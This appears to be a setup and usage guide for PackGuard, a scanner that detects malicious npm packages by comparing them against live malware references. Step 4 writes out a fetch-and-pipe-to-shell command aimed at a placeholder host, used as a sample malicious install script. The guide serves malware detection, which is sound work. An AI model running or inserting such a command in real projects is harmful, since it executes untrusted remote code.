# Running PackGuard from A to Z

This page goes from a clean checkout to a scored package in order: build the scanner, prepare the
reference sets, install stage 2, scan, and read the results. Every command is
run from the repository root unless a step says otherwise.

On Windows, the app does all of this in a window: see [`../frontend/README.md`](../frontend/README.md).

> **Malware safety.** The samples in `data/` are live malware. Extract and scan them only inside
> WSL or a virtual machine, never run `npm`, `node` or Windows Script Host on a sample, and never
> commit extracted files. On Windows, use the encrypted zips as references with `--ref-zip`, which
> unpacks nothing to disk.

| Step | What you do | Needed for |
|---|---|---|
| 1 | Install the tools | everything |
| 2 | Clone the repository | everything |
| 3 | Build the stage 1 scanner | stage 1 |
| 4 | Extract the malware references | stage 1 |
| 5 | Prepare benign references (optional) | `--mode known` |
| 6 | Build the app (Windows, optional) | the window |
| 7 | Install the stage 2 model (optional) | stage 2 |
| 8 | Prepare packages to scan | everything |
| 9 | Run a scan | |
| 10 | Read the results | |
| 11 | Run the tests | development |

## Fast path

For a first run on WSL or Linux with the full reference set and stage 2:

```bash
sudo apt update && sudo apt install -y build-essential pkg-config liblzma-dev curl unzip git python3-venv python3-pip
git clone https://github.com/fr9rx/PackGuard.git
cd PackGuard

make -j4
python3 scripts/build_reference_zips.py --set full

python3 -m venv ~/pg-stage2
~/pg-stage2/bin/pip install onnxruntime==1.23.2 tokenizers numpy
bash "stage 2 LLM Model/v8/install_model.sh"

mkdir -p ~/samples/scan ~/pg-reports
# put one folder or .tgz per package to scan in ~/samples/scan, named name@version

build/packguard --mode known \
    --ref-zip build/references/full/malware --benign-zip build/references/full/benign \
    -d ~/pg-reports ~/samples/scan/*
~/pg-stage2/bin/python "stage 2 LLM Model/v8/stage2_filter.py" --reports ~/pg-reports
```

The rest of this page explains each step and the alternatives.

## 1. Install the tools

| Tool | Version | Needed for |
|---|---|---|
| C compiler, GNU Make, pkg-config | C17 compiler (GCC 11+ / Clang 14+), Make 4.x | stage 1 |
| liblzma (xz) | 5.4.x or a recent 5.8.x, **never 5.6.0 or 5.6.1** | stage 1 |
| Rust toolchain and Windows SDK | Rust 1.100.1, chosen by `frontend/rust-toolchain.toml` | the app |
| Python | 3.10+ with `venv` (`python3-venv` on Debian/Ubuntu) | stage 2 and dataset scripts |
| Docker | any recent version, optional | container runs |
| zig 0.16+, CMake 3.20+, Make, optional | native Windows build |

Linux (Debian/Ubuntu) and WSL:

```bash
sudo apt update
sudo apt install -y build-essential pkg-config liblzma-dev curl unzip git python3-venv python3-pip
```

macOS:

```bash
xcode-select --install
brew install xz pkg-config
```

Rust, on any platform:

```bash
curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh
```

Check the liblzma version before building; 5.6.0 and 5.6.1 contain CVE-2024-3094:

```bash
xz --version
pkg-config --modversion liblzma
```

If your distribution ships 5.6.0 or 5.6.1, build 5.8.3 from source or use the Docker image.

## 2. Clone the repository

```bash
git clone https://github.com/fr9rx/PackGuard.git
cd PackGuard
```

The default branch is `main`. The release tags (`v6.0.0` and later) point at the same scanner generation.

## 3. Build the stage 1 scanner

Linux, macOS and WSL. The Makefile links liblzma statically, so the binary is self-contained:

```bash
make -j4
```

Windows PowerShell, which downloads xz 5.8.3, verifies its SHA-256 and builds `build\packguard.exe`:

```powershell
.\scripts\build-windows.ps1
```

Docker, which needs no local toolchain:

```bash
docker build -t packguard .
```

Check the build:

```bash
build/packguard -h            # build\packguard.exe -h on Windows
```

The C scanner only needs liblzma. ONNX Runtime is not linked into it: stage 2 runs in Python
(step 7) on the scanner's reports.

## 4. Extract the malware references

The scanner compares every chunk against a reference directory shaped
`<group>/<package>@<version>/<file>`. The shipped v1 and v2 sets are encrypted zips; extract all 16
into one parent directory, inside WSL or a VM. Or skip this step and pass the zips themselves with
`--ref-zip`: the reports are the same and nothing is unpacked to disk
([`folder-layout.md`](folder-layout.md#or-read-the-zips-directly-without-unpacking)).

v1 (5,904 packages in 4,778 code-shape groups, about 708 MiB extracted):

```bash
mkdir -p ~/packguard-data/v1/malware_js
for z in data/v1/malware_js_*.zip; do
    unzip -q -P infected "$z" -d ~/packguard-data/v1/malware_js
done

find ~/packguard-data/v1/malware_js -mindepth 2 -maxdepth 2 -type d | wc -l   # 5,904 packages
find ~/packguard-data/v1/malware_js -mindepth 1 -maxdepth 1 -type d | wc -l   # 4,778 groups
```

v2 (6,500 packages, one per code shape, with `install_scripts.txt`):

```bash
mkdir -p ~/packguard-data/v2/malware_js
for z in data/v2/malware_js_*.zip; do
    unzip -q -P infected "$z" -d ~/packguard-data/v2/malware_js
done

find ~/packguard-data/v2/malware_js -mindepth 2 -maxdepth 2 -type d | wc -l   # 6,500 packages
find ~/packguard-data/v2/malware_js -mindepth 1 -maxdepth 1 -type d | wc -l   # 6,500 groups
```

Use one set per run; do not mix v1 and v2. The parent directory is the reference directory passed
as the first positional argument.

You can also build a small custom set by hand:

```bash
mkdir -p refs/my-campaign/evil-pkg@1.0.0
cp samples/evil-pkg/index.js refs/my-campaign/evil-pkg@1.0.0/index.js
printf '%s\n' 'curl -s https://example.invalid/x | sh' \
    > refs/my-campaign/evil-pkg@1.0.0/install_scripts.txt
```

`my-campaign` is the group label. See [`folder-layout.md`](folder-layout.md) for the exact rules
and the shipped code-shape groups.

## 5. Prepare benign references (optional)

`--mode known` uses a benign reference set as a veto: a chunk only counts when it is closer to
malware than to benign code by a margin. Without it the mode still runs but warns and produces more
false alarms. `--mode new` does not use it at all.

Reproduce the v6 set used in the paper (5,211 packages, 171 MB of JavaScript):

```bash
python3 -I experiments/v6/scripts/fetch_benign_corpus.py   # raw tarballs -> ~/packguard-data/raw/npm
python3 -I experiments/v6/scripts/build_benign.py          # -> ~/packguard-data/v6/benign_refs
```

The first script expects the DataDog tree at `~/packguard-data/datadog` so it can exclude malicious
names; see [`dataset_index.md`](../dataset_index.md) for how that corpus was assembled. The second
writes a flat layout: `benign_refs/<name>@<version>/<file>`, with nested paths flattened with `__`.

For a quick hand-built set, unpack a few known-good npm tarballs:

```bash
mkdir -p benign_refs/left-pad@1.3.0
curl -fsSL https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz \
    | tar -xz --strip-components=1 -C benign_refs/left-pad@1.3.0
find benign_refs/left-pad@1.3.0 -name node_modules -prune -exec rm -rf {} +
```

Files must sit directly inside `<name>@<version>/`. Flatten any subfolder by replacing `/` with
`__`, for example `lib/pad.js` becomes `lib__pad.js`:

```bash
python3 - <<'PY'
import os
root = "benign_refs/left-pad@1.3.0"
for directory, _, files in os.walk(root, topdown=False):
    for name in files:
        source = os.path.join(directory, name)
        relative = os.path.relpath(source, root).replace(os.sep, "__")
        os.replace(source, os.path.join(root, relative))
PY
```

Pass the directory with `-B`, or zips of such a set with `--benign-zip`.

## 6. Build the app (Windows, optional)

```powershell
cd frontend
cargo build --release --locked -p packguard-window
cd ..
frontend\target\release\packguard-app.exe
```

The app starts `packguard.exe` itself and finds it in `build`. It also installs stage 2, so step 7 is not
needed for it. See [`../frontend/README.md`](../frontend/README.md).

## 7. Install the stage 2 model (optional)

Stage 2 v8.2 is a set of fine-tuned ModernBERT models exported to 8-bit ONNX. It runs on the CPU and
needs no GPU or PyTorch. The app installs it by itself (step 6). For the command line, make a Python
environment and download the model (147 MB), whose SHA-256 the installer checks.

Linux, WSL or macOS:

```bash
python3 -m venv ~/pg-stage2
~/pg-stage2/bin/pip install onnxruntime==1.23.2 tokenizers numpy
bash "stage 2 LLM Model/v8/install_model.sh"
~/pg-stage2/bin/python "stage 2 LLM Model/v8/stage2_filter.py" --self-test
```

Windows PowerShell:

```powershell
py -3.12 -m venv "$HOME\pg-stage2"
& "$HOME\pg-stage2\Scripts\pip" install onnxruntime==1.23.2 tokenizers numpy
powershell -ExecutionPolicy Bypass -File "stage 2 LLM Model\v8\install_model.ps1"
& "$HOME\pg-stage2\Scripts\python" "stage 2 LLM Model\v8\stage2_filter.py" --self-test
```

The model goes to `stage 2 LLM Model/v8/model_int8/`, which git ignores. The self-test should end with
`35/35 passed`.

### Retraining (optional)

Stage 2 is trained on a GPU from the v6 benign manifests and the v2 malware zips.
`prepare_stage2_v2_data.py` builds the training and validation JSONL files, and
`continuous_train_v2.py` / `train_modernbert_v2.py` run the training rounds. The rounds, flags and
hardware timings are in the [`v2` README](../stage%202%20LLM%20Model/v2/README.md). Running stage 2
only needs the installer above, so skip this unless you are changing the model.

## 8. Prepare packages to scan

Each package path is one package root in its normal npm layout. Package and version in the report
come from the folder name, so name folders `name@version`.

```bash
mkdir -p ~/samples/scan
curl -fsSL https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz \
    | tar -xz --strip-components=1 -C ~/samples/scan/left-pad@1.3.0

mkdir -p ~/samples/scan/my-test-pkg@1.0.0
cp some-checked-out-package/index.js ~/samples/scan/my-test-pkg@1.0.0/
```

The scanner reads `.js`, `.cjs` and `.mjs` files below the path (skipping `node_modules`) and the
root `package.json` install hooks (`preinstall`, `install`, `postinstall`). Never run `npm install`
on a sample.

## 9. Run a scan

### With the app

Choose a project folder or type an npm name, then press Scan. The references load once; later scans
start right away.

### With the C scanner

The scanner writes one JSON report per package with `-d`:

```bash
mkdir -p ~/pg-reports
build/packguard --mode known \
    -B ~/packguard-data/v6/benign_refs \
    -j 4 -d ~/pg-reports \
    ~/packguard-data/v1/malware_js ~/samples/scan/*
```

Use a glob of package folders, as above; passing a parent folder produces one report for the
parent, not one per package. Add `-o report.json` for a single report in a file instead. Use
`--mode new` without `-B` for previously unseen campaigns.

`--mode light` needs no malware and no benign set, only the two model files that come with PackGuard
(main [`README.md`](../README.md), "Light mode"):

```bash
build/packguard scan --mode light -d ~/pg-reports ~/samples/scan/*
```

Then let stage 2 read the reports. On the command line it reads only what stage 1 flagged: it adds
`stage2_prob` and `stage2_flagged` to each of these reports and sets `flagged` to the final verdict. In the app
it reads every package (step 6), and for that light mode has `--all-code`, which puts the code of every package
into its report.

```bash
~/pg-stage2/bin/python "stage 2 LLM Model/v8/stage2_filter.py" --reports ~/pg-reports
```

### With Docker

```bash
docker build -t packguard .
docker run --rm --network none \
    -v "$PWD/refs:/refs:ro" \
    -v "$PWD/benign_refs:/benign:ro" \
    -v "$PWD/samples:/work:ro" \
    packguard --mode known -B /benign /refs /work/left-pad@1.3.0
```

`--network none` and read-only mounts keep samples isolated. The image contains stage 1 only.

## 10. Read the results

The app shows each verdict with its reasons; [`../frontend/README.md`](../frontend/README.md) lists what
they mean. In a JSON report:

- `score` is the lowest NCD between the package and the malware references. Lower means more
  similar; `null` means the package had no JavaScript and no install scripts.
- `primitive_flagged` says whether the install-script rule (or, in `--mode new`, the behaviour rule)
  fired, and `primitive_hits` what it saw.
- `count_flagged` says whether the JavaScript count model fired: `count_score` is above
  `count_threshold`. Higher means more like malware, the other way round than `score`. `count_match`
  names the file. `count_score` is `null` when the package has no JavaScript.
- `count_grammar` is `true` when the count model read whole code shapes (`--grammar 1`). If it also flagged the
  package, `count_shapes` lists up to 5 shapes that weighed most in the best window; see
  [Reading code shapes](#reading-code-shapes).
- `script_model` (with `--script-model 1`) is the answer of the count model of install commands: `score` with its
  `threshold`, higher means more like malware, whether it `flagged` the package, whether the `keywords` rule would have, and
  the `text` that scored highest. `score` is `null` when no install script holds a command of its own.
- `install_trace` (with `--trace 1`) lists what the install scripts start. A `kind` of `js` was compared, counted and
  searched for keywords like any `.js` file, `shell` was read as more commands, `script` is a script of the `package.json`
  started with `npm run`, and `unread` is something Stage 1 cannot read, with the `reason`. **An `unread` entry is no sign of
  malware and never flags.** `from` names the file or script that starts it. `votes` says whether the keywords in started
  files count towards the verdict.
- `names` is `fixed` when the views and the count model read names that Node or the browser fix, such as `hostname`, instead of
  hiding them (`--fixed-names 1`). With `--grammar 1` the count model hides them even so.
- `word_points` (with `--word-points 1`) says which telling words the JavaScript uses. Each of `words` has the `word` itself or what
  a string is (`web address`, `IP address`, `shell command`, `path of keys or passwords`), its `kind` (`name`, `module` or `string`) and its
  `points`: 3 points mean that the share of malware packages that use it is 8 times the share of harmless ones. `score` is their sum, each word counted once per package,
  and the package is `flagged` when it is above `threshold`. `score` is `null` when the package has no JavaScript. The points are off by default because
  they missed their limit in v20. Only 11 words have points, and the heaviest, such as `getServers` and `userInfo`, are enough on their own, **so a
  package flagged only by them deserves a second look, not a verdict.**
- With `--mode light` a report has `"mode": "light"` and the answers of the count model, `word_points` and `script_model` as above, and three more:
  - `started_code` is the count model's answer for the code that the install scripts start, with the `file`.
  - `behaviour` compares what the whole package does with the maps in the model files. `steps` lists what spoke most for malware: an `action`, what
    it goes `into`, and its `points`.
  - `rules` lists every rule that `matched`, with what it is `about`. A `strong` one flags alone. The `points` of the others are added up, and flag from
    the `limit` on. `"unfinished": true` means that part of the package was not searched, and `because` says why, for example "it has more code than a scan searches". Such a package is always flagged, because filler can hide code.
- `stage2_prob` is the stage 2 probability that the package is malicious. It is missing when stage 1
  did not flag the package, because then it was not sent to the model.
- `flagged` is stage 1's verdict, and after stage 2 the final one: stage 1 **and** stage 2.

The JSON reports keep every chunk:

```json
{
  "package": "my-test-pkg",
  "version": "1.0.0",
  "score": 0.41,
  "flagged": true,
  "stage2_prob": 0.913,
  "stage2_flagged": true,
  "chunks": [
    { "file": "index.js", "kind": "js", "start": 0, "ncd": 0.41, "text": "..." }
  ]
}
```

Report keys are documented in the main [`README.md`](../README.md#scanner-output-format).

Exit status is 0 on success, 1 if any package failed and 2 for a usage error.

### Reading code shapes

```json
"count_shapes": [
  { "shape": "I.I(S)", "bits": 41.27, "times": 120 }
]
```

A shape is a piece of code with everything taken out that an author can choose freely. `bits` says how much it
speaks for malware in that window, all its occurrences together: with 10 bits, the malware table finds them about
1,000 times more likely than the harmless one. `times` is how often it occurs there. **A shape explains the score
and decides nothing.** Harmless code has the same shapes; only the score of the whole window is compared with the limit.

| Sign | Stands for |
|---|---|
| `I` | any name, `#I` a private one; a few telling names stay, such as `require`, `process` and `Buffer` |
| `S` | any string |
| `N` | any number |
| `R` | any regular expression |
| `?` | code that could not be read |
| `…` | a part that the shape leaves open, or the end of one that is too long to show |

So `I.I(S)` is a call such as `child.exec("ls")`, `I.I(…)` a call with any arguments, and `… + …` any sum.

Shapes are written in one standard form, so they can differ from the source: an arrow function appears as `function`,
`let` and `const` as `var`, `a > b` as `b < a`, `===` as `==`, and `while (x)` as `for (; x;)`. A shape may start in the
middle of something, and then shows a `)` or `}` that nothing opened.

### Choosing a mode

| | `--mode known` | `--mode new` | `--mode light` |
|---|---|---|---|
| Use for | renamed or mangled copies of known malware | previously unseen campaigns | scanning without any malware on the computer |
| Needs | malware set plus benign set (`-B`) | malware set only | two model files |
| Thresholds | 0.70 raw, 0.65 normalised, 0.50 install scripts | 0.50 raw | stored in the malware file; `--false-alarms` chooses how strict |
| Stage 1 measured | T1 97.5%, T2 94.2%, T3 94.2%, T4 96.7%, 2.2% benign flagged | 75.0% recall, 16.6% benign flagged (v5) | 80.5% recall, 2.9% of random npm packages flagged ([v21](../experiments/v21/README.md)) |
| Stage 2 | filters the remaining false alarms | optional | optional |

## 11. Run the tests

The app's tests (Windows):

```powershell
cd frontend
cargo test --release
cd ..
```

Zip and `.tgz` reading, with the harness built from `tests/archive_open_tgz_test/list_archive.c`:

```bash
python3 tests/archive_open_tgz_test/check.py build/list_archive
```

Scanner smoke checks:

```bash
build/packguard -h
build/packguard -j 2 refs/my-campaign tests/split_file_test/sample.txt   # custom set from step 4
```

Stage 2 self-test, which needs the installed model:

```bash
~/pg-stage2/bin/python "stage 2 LLM Model/v8/stage2_filter.py" --self-test
```

Reference-set checks before a long run:

```bash
find ~/packguard-data/v1/malware_js -mindepth 2 -maxdepth 2 -type d | wc -l   # packages
find ~/packguard-data/v1/malware_js -type f -name package.json | wc -l        # must be 0
find ~/packguard-data/v6/benign_refs -mindepth 2 -type d | wc -l              # must be 0
```

## Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `pkg-config: command not found` or `liblzma` not found | development package missing | install `pkg-config liblzma-dev` / `brew install xz pkg-config` |
| Build refuses liblzma 5.6.0 or 5.6.1 | backdoored release | install another version or build 5.8.3 from source |
| Scanner loads 0 packages | reference path one level too high or too low | pass the parent that directly contains the group folders |
| `--mode known` warns about the benign veto | no `-B` / `--benign-zip` | add a benign set or use `--mode new` |
| `wrong password (see --zip-password)` | the zips use another password | pass it with `--zip-password` |
| `AES encryption is not supported` or `zip64 files are not supported` | the zip was made with other settings | pack it again with classic zip encryption, under 65,535 files per zip |
| `No Stage 2 ... ONNX model found in ...` | model not installed | run the installer (step 7) |
| `ModuleNotFoundError: onnxruntime` or `tokenizers` | wrong interpreter | use the Python of the environment from step 7 |
| Antivirus deletes samples or paths are too long | Windows limits | use the zips with `--ref-zip`, or work inside WSL |
| `cargo: command not found` | Rust not installed | install it with rustup and open a new shell |

## Where to go next

- [`folder-layout.md`](folder-layout.md): the exact reference and scan tree, group names and checks.
- [`../dataset_index.md`](../dataset_index.md): where every dataset lives and how it was filtered.
- [`../experiments/v6/README.md`](../experiments/v6/README.md): the known mode's settings and results.
- [`../stage 2 LLM Model/v2/README.md`](../stage%202%20LLM%20Model/v2/README.md): stage 2 training,
  evaluation and the ONNX export.
- [`../frontend/README.md`](../frontend/README.md): the app.
